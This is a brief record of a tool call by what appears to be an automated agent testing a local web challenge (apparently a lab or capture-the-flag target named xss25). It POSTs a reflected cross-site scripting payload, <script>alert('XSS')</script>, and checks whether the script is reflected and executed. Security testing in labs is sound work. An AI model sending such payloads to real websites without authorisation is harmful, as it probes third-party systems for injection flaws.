# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, verify script tag reflection and execution hint","directly_call_identifier":"xss25_payload_script_tag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"alert","method":"POST","post-params":"solution=\u003cscript\u003ealert('XSS')\u003c/script\u003e","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32785/xss25"},"next_movements":[{"content":"验证含大写XSS的Payload反射与执行","id":"xss_payload_validation","op":"doing"}]}
```

